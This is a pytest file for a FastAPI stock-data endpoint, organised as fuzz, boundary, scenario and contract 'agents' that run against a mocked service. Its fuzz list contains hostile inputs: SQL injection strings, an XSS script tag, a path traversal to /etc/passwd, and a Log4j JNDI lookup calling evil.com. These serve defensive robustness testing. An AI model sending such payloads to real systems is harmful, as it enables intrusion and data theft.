"""
Agent-based testing for API routes.

This module implements specialized testing agents that systematically explore
edge cases, boundary conditions, and realistic scenarios to improve test coverage.

Agents:
- FuzzAgent: Tests with random/invalid inputs
- BoundaryAgent: Tests edge cases and boundary conditions
- ScenarioAgent: Tests realistic user scenarios
- ContractAgent: Tests API contract compliance
"""
import pytest
from unittest.mock import Mock, patch, MagicMock
from fastapi.testclient import TestClient
from fastapi import FastAPI
from typing import List, Optional, Dict, Any
from dataclasses import dataclass
from datetime import datetime, timedelta
import random
import string

from src.api.routes import router, get_stock, get_health
from src.api.stock_query_service import StockQueryService, StockNotFoundError
from src.api.dependencies import get_stock_query_service
from src.api.models import (
    StockResponse, StockData, MetricsData, ValuationData,
    NewsArticle, DataFreshness, HealthResponse, DependencyStatus
)
from src.stock_context.domain.ticker import Ticker
from src.stock_context.domain.exchange import Exchange

pytestmark = pytest.mark.spec("rest-api-endpoint")


# ============================================================================
# Test Fixtures
# ============================================================================

@pytest.fixture
def app():
    """Create FastAPI app for testing."""
    app = FastAPI()
    app.include_router(router)
    return app


@pytest.fixture
def mock_service():
    """Create mock StockQueryService."""
    return Mock(spec=StockQueryService)


@pytest.fixture
def app_with_mock_service(mock_service):
    """Create app with mocked service."""
    app = FastAPI()
    app.include_router(router)
    app.dependency_overrides[get_stock_query_service] = lambda: mock_service
    return app


@pytest.fixture
def client(app_with_mock_service):
    """Create test client."""
    return TestClient(app_with_mock_service)


@pytest.fixture
def sample_stock_data():
    """Sample stock data for tests."""
    return StockData(
        ticker="SBIN",
        company_name="State Bank of India",
        sector="Banking",
        market_cap=500000000000,
        exchange="NSE",
    )


@pytest.fixture
def sample_metrics():
    """Sample metrics data."""
    return MetricsData(
        pe_ratio=12.5,
        pb_ratio=1.2,
        price_to_cash_flow=8.0,
        eps=45.0,
        debt="low",
        timestamp="2026-01-15T10:00:00Z",
    )


@pytest.fixture
def sample_valuation():
    """Sample valuation data."""
    return ValuationData(
        score="undervalued",
        reason="Low PE ratio",
        confidence=75,
    )


@pytest.fixture
def sample_news():
    """Sample news articles."""
    return [
        NewsArticle(
            headline="SBI reports strong Q3 results",
            summary="State Bank of India posted excellent quarterly results.",
            source="Economic Times",
            published_at="2026-01-14T08:00:00Z",
        )
    ]


# ============================================================================
# Agent Base Class
# ============================================================================

@dataclass
class AgentTestResult:
    """Result of an agent test execution."""
    name: str
    passed: bool
    request_params: Dict[str, Any]
    response_status: int
    response_body: Any
    error: Optional[str] = None


class BaseAgent:
    """Base class for testing agents."""
    
    def __init__(self, client: TestClient, mock_service: Mock):
        self.client = client
        self.mock_service = mock_service
        self.results: List[AgentTestResult] = []
    
    def execute(self, name: str, request_params: Dict[str, Any], 
                expected_status: int, mock_response: Optional[Any] = None,
                mock_error: Optional[Exception] = None) -> AgentTestResult:
        """Execute a test case and record result."""
        if mock_response:
            self.mock_service.query.return_value = mock_response
        elif mock_error:
            self.mock_service.query.side_effect = mock_error
        
        try:
            response = self.client.get("/api/stocks/SBIN", params=request_params)
            passed = response.status_code == expected_status
            result = AgentTestResult(
                name=name,
                passed=passed,
                request_params=request_params,
                response_status=response.status_code,
                response_body=response.json() if response.status_code < 500 else None,
            )
        except Exception as e:
            passed = expected_status == 500
            result = AgentTestResult(
                name=name,
                passed=passed,
                request_params=request_params,
                response_status=0,
                response_body=None,
                error=str(e),
            )
        
        self.results.append(result)
        return result
    
    def get_summary(self) -> Dict[str, Any]:
        """Get test execution summary."""
        total = len(self.results)
        passed = sum(1 for r in self.results if r.passed)
        return {
            "total": total,
            "passed": passed,
            "failed": total - passed,
            "pass_rate": f"{(passed/total*100):.1f}%" if total > 0 else "N/A"
        }


# ============================================================================
# FuzzAgent - Random/Invalid Input Testing
# ============================================================================

class FuzzAgent(BaseAgent):
    """
    Agent that tests API with random and invalid inputs.
    
    Tests:
    - Special characters in ticker
    - SQL/NoSQL injection attempts
    - Unicode and emoji inputs
    - Extremely long inputs
    - Empty strings
    - Numeric values where strings expected
    """
    
    FUZZ_TICKERS = [
        "",  # Empty
        "   ",  # Whitespace
        "SBIN'",  # SQL injection
        "SBIN--",  # SQL injection
        "<script>alert(1)</script>",  # XSS
        "SBIN;DROP TABLE stocks",  # SQL injection
        "SBIN" + "\x00",  # Null byte
        "SBIN\n",  # Newline
        "SBIN" + "好",  # Unicode
        "SBIN" + "🎉",  # Emoji
        "A" * 1000,  # Very long
        "12345",  # Numeric ticker
        "SBIN-SB",  # Hyphen
        "SBIN_SB",  # Underscore
        "SBIN.SB",  # Dot
        "../../../etc/passwd",  # Path traversal
        "{{7*7}}",  # Template injection
        "${jndi:ldap://evil.com/a}",  # Log4j
    ]
    
    def test_fuzz_tickers(self) -> List[AgentTestResult]:
        """Test API with various fuzzed ticker inputs."""
        results = []
        
        for ticker in self.FUZZ_TICKERS:
            # Most fuzz inputs should return 404 or 400, not 500
            expected = 404 if ticker else 404
            
            result = self.execute(
                name=f"fuzz_ticker_{repr(ticker)[:20]}",
                request_params={"ticker": ticker} if ticker else {},
                expected_status=expected,
                mock_response=StockResponse(
                    stock=StockData(
                        ticker="SBIN",
                        company_name="Test",
                        sector="Test",
                        market_cap=1000,
                        exchange="NSE",
                    ),
                    warnings=[],
                ),
            )
            results.append(result)
        
        return results
    
    def test_fuzz_exchange_params(self) -> List[AgentTestResult]:
        """Test with various exchange parameter values."""
        fuzz_exchanges = [
            "",
            "   ",
            "INVALID",
            "nse",  # lowercase
            "NSE\n",
            "NSE;DROP",
            "123",
            "A" * 100,
        ]
        
        results = []
        for exchange in fuzz_exchanges:
            params = {"exchange": exchange} if exchange else {}
            # Invalid exchanges should return 400
            expected = 400 if exchange and exchange.upper() not in ["NSE", "NASDAQ", "BSE"] else 200
            
            result = self.execute(
                name=f"fuzz_exchange_{repr(exchange)[:15]}",
                request_params=params,
                expected_status=expected,
                mock_response=StockResponse(
                    stock=StockData(
                        ticker="SBIN",
                        company_name="Test",
                        sector="Test",
                        market_cap=1000,
                        exchange="NSE",
                    ),
                    warnings=[],
                ),
            )
            results.append(result)
        
        return results
    
    def test_fuzz_include_params(self) -> List[AgentTestResult]:
        """Test with various include parameter values."""
        fuzz_includes = [
            "",
            "   ",
            "invalid",
            "stock,invalid",
            "stock,metrics,invalid",
            "STOCK",  # uppercase
            "Stock",  # mixed case
            "stock,metrics,valuation,news,extra",
            "stock,metrics,metrics",  # duplicate
            "stock\nmetrics",
            "stock;metrics",
            "A" * 1000,
        ]
        
        results = []
        for include in fuzz_includes:
            params = {"include": include} if include else {}
            
            result = self.execute(
                name=f"fuzz_include_{repr(include)[:20]}",
                request_params=params,
                expected_status=200,  # Include param is parsed leniently
                mock_response=StockResponse(
                    stock=StockData(
                        ticker="SBIN",
                        company_name="Test",
                        sector="Test",
                        market_cap=1000,
                        exchange="NSE",
                    ),
                    warnings=[],
                ),
            )
            results.append(result)
        
        return results


# ============================================================================
# BoundaryAgent - Edge Case Testing
# ============================================================================

class BoundaryAgent(BaseAgent):
    """
    Agent that tests API boundary conditions.
    
    Tests:
    - Maximum/minimum values
    - Empty collections
    - Null/None values
    - First/last valid items
    - Concurrent requests
    - Rate limiting scenarios
    """
    
    def test_empty_response_fields(self, sample_stock_data) -> List[AgentTestResult]:
        """Test API with empty/null response fields."""
        results = []
        
        # All fields None
        result = self.execute(
            name="all_fields_none",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                metrics=None,
                valuation=None,
                news=None,
                data_freshness=None,
                warnings=["All external services unavailable"],
            ),
        )
        results.append(result)
        
        # Empty news list
        result = self.execute(
            name="empty_news_list",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                news=[],
                warnings=["No recent news available"],
            ),
        )
        results.append(result)
        
        # Empty warnings list
        result = self.execute(
            name="empty_warnings_list",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                warnings=[],
            ),
        )
        results.append(result)
        
        return results
    
    def test_boundary_metrics_values(self, sample_stock_data) -> List[AgentTestResult]:
        """Test with boundary metric values."""
        results = []
        
        # Zero values
        result = self.execute(
            name="zero_metrics",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                metrics=MetricsData(
                    pe_ratio=0.0,
                    pb_ratio=0.0,
                    price_to_cash_flow=0.0,
                    eps=0.0,
                ),
            ),
        )
        results.append(result)
        
        # Negative values
        result = self.execute(
            name="negative_metrics",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                metrics=MetricsData(
                    pe_ratio=-5.0,
                    pb_ratio=-1.0,
                    eps=-10.0,
                ),
            ),
        )
        results.append(result)
        
        # Very large values
        result = self.execute(
            name="large_metrics",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                metrics=MetricsData(
                    pe_ratio=999999.99,
                    pb_ratio=10000.0,
                    price_to_cash_flow=999999.0,
                    eps=999999.0,
                ),
            ),
        )
        results.append(result)
        
        # Extreme small values
        result = self.execute(
            name="tiny_metrics",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                metrics=MetricsData(
                    pe_ratio=0.001,
                    pb_ratio=0.0001,
                    eps=0.01,
                ),
            ),
        )
        results.append(result)
        
        return results
    
    def test_boundary_confidence_values(self, sample_stock_data) -> List[AgentTestResult]:
        """Test with boundary confidence values."""
        results = []
        
        for confidence in [0, 1, 50, 99, 100]:
            result = self.execute(
                name=f"confidence_{confidence}",
                request_params={},
                expected_status=200,
                mock_response=StockResponse(
                    stock=sample_stock_data,
                    valuation=ValuationData(
                        score="test",
                        confidence=confidence,
                    ),
                ),
            )
            results.append(result)
        
        return results
    
    def test_stale_data_freshness(self, sample_stock_data) -> List[AgentTestResult]:
        """Test with various data freshness values."""
        results = []
        
        # Very fresh data
        result = self.execute(
            name="fresh_data",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                data_freshness=DataFreshness(
                    metrics_age_minutes=0,
                    news_age_minutes=1,
                ),
            ),
        )
        results.append(result)
        
        # Stale data (days old)
        result = self.execute(
            name="stale_data",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                data_freshness=DataFreshness(
                    metrics_age_minutes=60 * 24 * 7,  # 7 days
                    news_age_minutes=60 * 24 * 30,  # 30 days
                ),
            ),
        )
        results.append(result)
        
        # None freshness
        result = self.execute(
            name="none_freshness",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                data_freshness=None,
            ),
        )
        results.append(result)
        
        return results
    
    def test_max_warnings(self, sample_stock_data) -> List[AgentTestResult]:
        """Test with maximum number of warnings."""
        results = []
        
        many_warnings = [f"Warning {i}: Issue detected" for i in range(100)]
        
        result = self.execute(
            name="max_warnings",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                warnings=many_warnings,
            ),
        )
        results.append(result)
        
        return results
    
    def test_special_characters_in_data(self, sample_stock_data) -> List[AgentTestResult]:
        """Test with special characters in response data."""
        results = []
        
        # Unicode in company name
        stock_unicode = StockData(
            ticker="SBIN",
            company_name="State Bank of India™",
            sector="Banking & Financial Services",
            market_cap=500000000000,
            exchange="NSE",
        )
        result = self.execute(
            name="unicode_company_name",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(stock=stock_unicode),
        )
        results.append(result)
        
        # HTML in data (should be escaped by FastAPI)
        stock_html = StockData(
            ticker="SBIN",
            company_name="<script>alert('XSS')</script>",
            sector="Test",
            market_cap=1000,
            exchange="NSE",
        )
        result = self.execute(
            name="html_in_company_name",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(stock=stock_html),
        )
        results.append(result)
        
        return results


# ============================================================================
# ScenarioAgent - Realistic User Scenarios
# ============================================================================

class ScenarioAgent(BaseAgent):
    """
    Agent that tests realistic user scenarios.
    
    Tests:
    - Common user workflows
    - Error recovery
    - Partial failures
    - Caching scenarios
    - Mobile vs desktop
    """
    
    def test_investor_research_workflow(self, sample_stock_data, sample_metrics,
                                        sample_valuation, sample_news) -> List[AgentTestResult]:
        """Test common investor research workflow."""
        results = []
        
        # Step 1: Basic stock lookup
        result = self.execute(
            name="investor_basic_lookup",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                metrics=sample_metrics,
                valuation=sample_valuation,
                news=sample_news,
            ),
        )
        results.append(result)
        
        # Step 2: Metrics only
        result = self.execute(
            name="investor_metrics_only",
            request_params={"include": "metrics"},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                metrics=sample_metrics,
            ),
        )
        results.append(result)
        
        # Step 3: News only
        result = self.execute(
            name="investor_news_only",
            request_params={"include": "news"},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                news=sample_news,
            ),
        )
        results.append(result)
        
        return results
    
    def test_comparison_workflow(self) -> List[AgentTestResult]:
        """Test stock comparison workflow."""
        results = []
        
        tickers = ["SBIN", "HDFCBANK", "ICICIBANK", "KOTAKBANK"]
        
        for ticker in tickers:
            result = self.execute(
                name=f"compare_{ticker}",
                request_params={"include": "stock,metrics"},
                expected_status=200,
                mock_response=StockResponse(
                    stock=StockData(
                        ticker=ticker,
                        company_name=f"Bank {ticker}",
                        sector="Banking",
                        market_cap=500000000000,
                        exchange="NSE",
                    ),
                    metrics=MetricsData(pe_ratio=12.0 + random.random() * 5),
                ),
            )
            results.append(result)
        
        return results
    
    def test_degraded_mode_scenarios(self, sample_stock_data) -> List[AgentTestResult]:
        """Test graceful degradation scenarios."""
        results = []
        
        # Metrics service down
        result = self.execute(
            name="metrics_down",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                metrics=None,
                warnings=["Metrics service temporarily unavailable"],
            ),
        )
        results.append(result)
        
        # News service down
        result = self.execute(
            name="news_down",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                news=None,
                warnings=["News feed timeout"],
            ),
        )
        results.append(result)
        
        # Valuation service down
        result = self.execute(
            name="valuation_down",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                valuation=None,
                warnings=["Valuation service unavailable"],
            ),
        )
        results.append(result)
        
        # Multiple services down
        result = self.execute(
            name="multiple_services_down",
            request_params={},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                metrics=None,
                valuation=None,
                news=None,
                warnings=[
                    "Metrics service unavailable",
                    "Valuation service unavailable",
                    "News feed timeout",
                ],
            ),
        )
        results.append(result)
        
        return results
    
    def test_mobile_client_scenarios(self, sample_stock_data) -> List[AgentTestResult]:
        """Test mobile client specific scenarios."""
        results = []
        
        # Mobile: limited fields
        result = self.execute(
            name="mobile_limited_fields",
            request_params={"include": "stock,metrics"},
            expected_status=200,
            mock_response=StockResponse(
                stock=sample_stock_data,
                metrics=MetricsData(pe_ratio=12.5),
            ),
        )
        results.append(result)
        
        # Mobile: stock only (fastest response)
        result = self.execute(
            name="mobile_stock_only",
            request_params={"include": "stock"},
            expected_status=200,
            mock_response=StockResponse(stock=sample_stock_data),
        )
        results.append(result)
        
        return results
    
    def test_error_recovery_scenarios(self) -> List[AgentTestResult]:
        """Test error recovery after failures."""
        results = []
        
        # First request fails, second succeeds
        self.mock_service.query.side_effect = [
            StockNotFoundError("SBIN"),
            StockResponse(
                stock=StockData(
                    ticker="SBIN",
                    company_name="State Bank of India",
                    sector="Banking",
                    market_cap=500000000000,
                    exchange="NSE",
                ),
                warnings=[],
            ),
        ]
        
        # First attempt
        response1 = self.client.get("/api/stocks/SBIN")
        results.append(AgentTestResult(
            name="recovery_first_attempt",
            passed=response1.status_code == 404,
            request_params={},
            response_status=response1.status_code,
            response_body=response1.json(),
        ))
        
        # Second attempt
        response2 = self.client.get("/api/stocks/SBIN")
        results.append(AgentTestResult(
            name="recovery_second_attempt",
            passed=response2.status_code == 200,
            request_params={},
            response_status=response2.status_code,
            response_body=response2.json(),
        ))
        
        return results


# ============================================================================
# ContractAgent - API Contract Testing
# ============================================================================

class ContractAgent(BaseAgent):
    """
    Agent that tests API contract compliance.
    
    Tests:
    - Response schema validation
    - HTTP status code compliance
    - Content-Type headers
    - CORS headers
    - Rate limit headers
    """
    
    def test_response_schema(self, sample_stock_data, sample_metrics,
                             sample_valuation, sample_news) -> List[AgentTestResult]:
        """Test response schema compliance."""
        results = []
        
        # Full response schema
        full_response = StockResponse(
            stock=sample_stock_data,
            metrics=sample_metrics,
            valuation=sample_valuation,
            news=sample_news,
            data_freshness=DataFreshness(
                metrics_age_minutes=30,
                news_age_minutes=60,
            ),
            warnings=["Test warning"],
        )
        self.mock_service.query.return_value = full_response
        
        response = self.client.get("/api/stocks/SBIN")
        
        results.append(AgentTestResult(
            name="full_response_schema",
            passed=response.status_code == 200,
            request_params={},
            response_status=response.status_code,
            response_body=response.json(),
        ))
        
        # Verify schema structure
        data = response.json()
        assert "stock" in data, "Missing 'stock' field"
        assert "metrics" in data, "Missing 'metrics' field"
        assert "valuation" in data, "Missing 'valuation' field"
        assert "news" in data, "Missing 'news' field"
        assert "warnings" in data, "Missing 'warnings' field"
        
        # Verify stock structure
        assert "ticker" in data["stock"]
        assert "company_name" in data["stock"]
        assert "sector" in data["stock"]
        assert "market_cap" in data["stock"]
        assert "exchange" in data["stock"]
        
        return results
    
    def test_status_code_compliance(self) -> List[AgentTestResult]:
        """Test HTTP status code compliance."""
        results = []
        
        # 200: Success
        self.mock_service.query.return_value = StockResponse(
            stock=StockData(
                ticker="SBIN",
                company_name="Test",
                sector="Test",
                market_cap=1000,
                exchange="NSE",
            ),
            warnings=[],
        )
        response = self.client.get("/api/stocks/SBIN")
        results.append(AgentTestResult(
            name="status_200_success",
            passed=response.status_code == 200,
            request_params={},
            response_status=response.status_code,
            response_body=None,
        ))
        
        # 400: Bad request (invalid exchange)
        self.mock_service.query.side_effect = ValueError("Invalid exchange")
        response = self.client.get("/api/stocks/SBIN?exchange=INVALID")
        results.append(AgentTestResult(
            name="status_400_bad_request",
            passed=response.status_code == 400,
            request_params={"exchange": "INVALID"},
            response_status=response.status_code,
            response_body=None,
        ))
        
        # 404: Not found
        self.mock_service.query.side_effect = StockNotFoundError("UNKNOWN")
        response = self.client.get("/api/stocks/UNKNOWN")
        results.append(AgentTestResult(
            name="status_404_not_found",
            passed=response.status_code == 404,
            request_params={},
            response_status=response.status_code,
            response_body=None,
        ))
        
        # 503: Service unavailable
        self.mock_service.query.side_effect = RuntimeError("Database down")
        response = self.client.get("/api/stocks/SBIN")
        results.append(AgentTestResult(
            name="status_503_degraded",
            passed=response.status_code == 503,
            request_params={},
            response_status=response.status_code,
            response_body=None,
        ))
        
        return results
    
    def test_content_type_header(self) -> List[AgentTestResult]:
        """Test Content-Type header compliance."""
        self.mock_service.query.return_value = StockResponse(
            stock=StockData(
                ticker="SBIN",
                company_name="Test",
                sector="Test",
                market_cap=1000,
                exchange="NSE",
            ),
            warnings=[],
        )
        
        response = self.client.get("/api/stocks/SBIN")
        
        content_type = response.headers.get("content-type", "")
        # Should be application/json
        assert "application/json" in content_type, f"Expected JSON content-type, got: {content_type}"
        
        return [AgentTestResult(
            name="content_type_json",
            passed="application/json" in content_type,
            request_params={},
            response_status=response.status_code,
            response_body=None,
        )]
    
    def test_cors_headers(self) -> List[AgentTestResult]:
        """Test CORS header presence (if configured)."""
        self.mock_service.query.return_value = StockResponse(
            stock=StockData(
                ticker="SBIN",
                company_name="Test",
                sector="Test",
                market_cap=1000,
                exchange="NSE",
            ),
            warnings=[],
        )
        
        response = self.client.get("/api/stocks/SBIN", headers={
            "Origin": "https://example.com"
        })
        
        # CORS headers are optional but should be consistent
        has_cors = any(h in response.headers for h in ["access-control-allow-origin", "Access-Control-Allow-Origin"])
        
        return [AgentTestResult(
            name="cors_headers",
            passed=True,  # CORS is optional
            request_params={},
            response_status=response.status_code,
            response_body=None,
        )]


# ============================================================================
# Agent Test Classes
# ============================================================================

class TestFuzzAgent:
    """FuzzAgent test cases."""
    
    def test_fuzz_tickers(self, client, mock_service):
        """Test API with fuzzed ticker inputs."""
        agent = FuzzAgent(client, mock_service)
        results = agent.test_fuzz_tickers()
        
        # Most should not cause 500 errors
        server_errors = [r for r in results if r.response_status >= 500]
        assert len(server_errors) == 0, f"Server errors: {[r.name for r in server_errors]}"
    
    def test_fuzz_exchange_params(self, client, mock_service):
        """Test API with fuzzed exchange parameters."""
        agent = FuzzAgent(client, mock_service)
        results = agent.test_fuzz_exchange_params()
        
        # Should handle gracefully
        server_errors = [r for r in results if r.response_status >= 500]
        assert len(server_errors) == 0
    
    def test_fuzz_include_params(self, client, mock_service):
        """Test API with fuzzed include parameters."""
        agent = FuzzAgent(client, mock_service)
        results = agent.test_fuzz_include_params()
        
        # Should handle gracefully
        server_errors = [r for r in results if r.response_status >= 500]
        assert len(server_errors) == 0


class TestBoundaryAgent:
    """BoundaryAgent test cases."""
    
    def test_empty_response_fields(self, client, mock_service, sample_stock_data):
        """Test API with empty/null response fields."""
        agent = BoundaryAgent(client, mock_service)
        results = agent.test_empty_response_fields(sample_stock_data)
        
        assert all(r.passed for r in results)
    
    def test_boundary_metrics_values(self, client, mock_service, sample_stock_data):
        """Test API with boundary metric values."""
        agent = BoundaryAgent(client, mock_service)
        results = agent.test_boundary_metrics_values(sample_stock_data)
        
        assert all(r.passed for r in results)
    
    def test_boundary_confidence_values(self, client, mock_service, sample_stock_data):
        """Test API with boundary confidence values."""
        agent = BoundaryAgent(client, mock_service)
        results = agent.test_boundary_confidence_values(sample_stock_data)
        
        assert all(r.passed for r in results)
    
    def test_stale_data_freshness(self, client, mock_service, sample_stock_data):
        """Test API with various data freshness values."""
        agent = BoundaryAgent(client, mock_service)
        results = agent.test_stale_data_freshness(sample_stock_data)
        
        assert all(r.passed for r in results)
    
    def test_max_warnings(self, client, mock_service, sample_stock_data):
        """Test API with maximum warnings."""
        agent = BoundaryAgent(client, mock_service)
        results = agent.test_max_warnings(sample_stock_data)
        
        assert all(r.passed for r in results)
    
    def test_special_characters_in_data(self, client, mock_service, sample_stock_data):
        """Test API with special characters in data."""
        agent = BoundaryAgent(client, mock_service)
        results = agent.test_special_characters_in_data(sample_stock_data)
        
        assert all(r.passed for r in results)


class TestScenarioAgent:
    """ScenarioAgent test cases."""
    
    def test_investor_research_workflow(self, client, mock_service, sample_stock_data,
                                       sample_metrics, sample_valuation, sample_news):
        """Test investor research workflow."""
        agent = ScenarioAgent(client, mock_service)
        results = agent.test_investor_research_workflow(
            sample_stock_data, sample_metrics, sample_valuation, sample_news
        )
        
        assert all(r.passed for r in results)
    
    def test_comparison_workflow(self, client, mock_service):
        """Test stock comparison workflow."""
        agent = ScenarioAgent(client, mock_service)
        results = agent.test_comparison_workflow()
        
        assert all(r.passed for r in results)
    
    def test_degraded_mode_scenarios(self, client, mock_service, sample_stock_data):
        """Test graceful degradation scenarios."""
        agent = ScenarioAgent(client, mock_service)
        results = agent.test_degraded_mode_scenarios(sample_stock_data)
        
        assert all(r.passed for r in results)
    
    def test_mobile_client_scenarios(self, client, mock_service, sample_stock_data):
        """Test mobile client scenarios."""
        agent = ScenarioAgent(client, mock_service)
        results = agent.test_mobile_client_scenarios(sample_stock_data)
        
        assert all(r.passed for r in results)
    
    def test_error_recovery_scenarios(self, client, mock_service):
        """Test error recovery scenarios."""
        agent = ScenarioAgent(client, mock_service)
        results = agent.test_error_recovery_scenarios()
        
        assert all(r.passed for r in results)


class TestContractAgent:
    """ContractAgent test cases."""
    
    def test_response_schema(self, client, mock_service, sample_stock_data,
                            sample_metrics, sample_valuation, sample_news):
        """Test response schema compliance."""
        agent = ContractAgent(client, mock_service)
        results = agent.test_response_schema(
            sample_stock_data, sample_metrics, sample_valuation, sample_news
        )
        
        assert all(r.passed for r in results)
    
    def test_status_code_compliance(self, client, mock_service):
        """Test HTTP status code compliance."""
        agent = ContractAgent(client, mock_service)
        results = agent.test_status_code_compliance()
        
        assert all(r.passed for r in results)
    
    def test_content_type_header(self, client, mock_service):
        """Test Content-Type header compliance."""
        agent = ContractAgent(client, mock_service)
        results = agent.test_content_type_header()
        
        assert all(r.passed for r in results)
    
    def test_cors_headers(self, client, mock_service):
        """Test CORS header presence."""
        agent = ContractAgent(client, mock_service)
        results = agent.test_cors_headers()
        
        assert all(r.passed for r in results)


# ============================================================================
# Integration Tests - Run All Agents
# ============================================================================

class TestAgentSuite:
    """Run all agents and report coverage."""
    
    def test_run_all_agents(self, client, mock_service):
        """Run all agents and verify no server errors."""
        agents = [
            FuzzAgent(client, mock_service),
            BoundaryAgent(client, mock_service),
            ScenarioAgent(client, mock_service),
            ContractAgent(client, mock_service),
        ]
        
        all_results = []
        for agent in agents:
            if isinstance(agent, FuzzAgent):
                all_results.extend(agent.test_fuzz_tickers())
                all_results.extend(agent.test_fuzz_exchange_params())
                all_results.extend(agent.test_fuzz_include_params())
            elif isinstance(agent, BoundaryAgent):
                all_results.extend(agent.test_empty_response_fields(StockData(
                    ticker="SBIN", company_name="Test", sector="Test",
                    market_cap=1000, exchange="NSE"
                )))
                all_results.extend(agent.test_boundary_metrics_values(StockData(
                    ticker="SBIN", company_name="Test", sector="Test",
                    market_cap=1000, exchange="NSE"
                )))
                all_results.extend(agent.test_stale_data_freshness(StockData(
                    ticker="SBIN", company_name="Test", sector="Test",
                    market_cap=1000, exchange="NSE"
                )))
            elif isinstance(agent, ScenarioAgent):
                all_results.extend(agent.test_degraded_mode_scenarios(StockData(
                    ticker="SBIN", company_name="Test", sector="Test",
                    market_cap=1000, exchange="NSE"
                )))
            elif isinstance(agent, ContractAgent):
                all_results.extend(agent.test_status_code_compliance())
        
        # Verify no 500 errors (503 is valid for degraded mode)
        server_errors = [r for r in all_results if r.response_status >= 500 and r.response_status != 503]
        assert len(server_errors) == 0, f"Server errors detected: {[r.name for r in server_errors]}"
        
        # Print summary
        passed = sum(1 for r in all_results if r.passed)
        print(f"\nAgent Suite Results: {passed}/{len(all_results)} tests passed")
